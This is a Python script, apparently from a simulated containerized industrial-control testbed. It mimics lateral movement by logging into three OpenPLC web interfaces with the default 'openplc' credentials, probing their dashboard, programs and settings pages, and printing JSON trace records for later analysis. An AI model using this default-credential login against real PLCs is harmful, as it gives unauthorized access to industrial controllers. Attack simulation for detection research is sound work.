#!/usr/bin/env python3
"""Lateral movement through remote services FROM THE ATTACKER CONTAINER.

SIMULATED containerized testbed, internal zone without Internet access: authenticated access to the
OpenPLC web interfaces from a supervision host.
"""
from __future__ import annotations

import json
import os
from datetime import datetime, timezone

import requests

PLC_IP = {"plc1": "172.30.20.11", "plc2": "172.30.20.12", "plc3": "172.30.20.13"}
PAGES = ["dashboard", "programs", "settings"]


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def main() -> None:
    user = os.environ.get("OPENPLC_USER", "openplc")
    pwd = os.environ.get("OPENPLC_PASSWORD", "openplc")
    reached, sessions = [], 0

    for plc, ip in PLC_IP.items():
        base = f"http://{ip}:8080"
        s = requests.Session()
        try:
            r = s.post(f"{base}/login", data={"username": user, "password": pwd}, timeout=10)
            open_ = "logout" in r.text or "dashboard" in r.url
            if open_:
                sessions += 1
                pages = {}
                for p in PAGES:
                    try:
                        pages[p] = s.get(f"{base}/{p}", timeout=10).status_code
                    except requests.RequestException:
                        pages[p] = "erreur"
                reached.append({"plc": plc, "ip": ip, "pages": pages})
        except requests.RequestException:
            pass

    trace(action="mouvement_lateral", source="hote_non_autorise", service="openplc_web",
          devices=[a["plc"] for a in reached], sessions=sessions, detail=reached,
          resultat="ok" if sessions else "echec")


if __name__ == "__main__":
    main()
